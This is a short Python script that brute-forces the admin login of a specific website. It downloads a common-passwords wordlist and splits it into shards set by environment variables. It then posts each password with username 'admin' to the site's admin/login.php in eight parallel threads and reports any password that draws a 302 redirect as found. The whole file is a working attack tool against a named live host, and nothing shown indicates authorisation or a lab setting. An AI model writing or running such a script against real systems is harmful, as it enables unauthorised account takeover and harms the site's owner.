import os,requests,sys,concurrent.futures
BASE=int(os.environ.get('BASE','0')); IDX=int(os.environ['IDX']); shard=BASE+IDX
url='https://raw.githubusercontent.com/danielmiessler/SecLists/master/Passwords/Common-Credentials/100k-most-used-passwords-NCSC.txt'
lines=requests.get(url,timeout=30).text.splitlines(); ps=lines[shard*100:(shard+1)*100]
B='https://mining.aipopo.click/admin/login.php'; found=[]
def one(p):
    try:
        r=requests.post(B,data={'username':'admin','password':p},allow_redirects=False,timeout=12)
        return p,r.status_code
    except Exception: return p,-1
counts={}
with concurrent.futures.ThreadPoolExecutor(max_workers=8) as ex:
    for p,st in ex.map(one,ps):
        counts[st]=counts.get(st,0)+1
        if st==302: found.append(p)
print('DONE',shard,'n',len(ps),'counts',counts,'FOUND',found,flush=True)
if found: sys.exit(1)
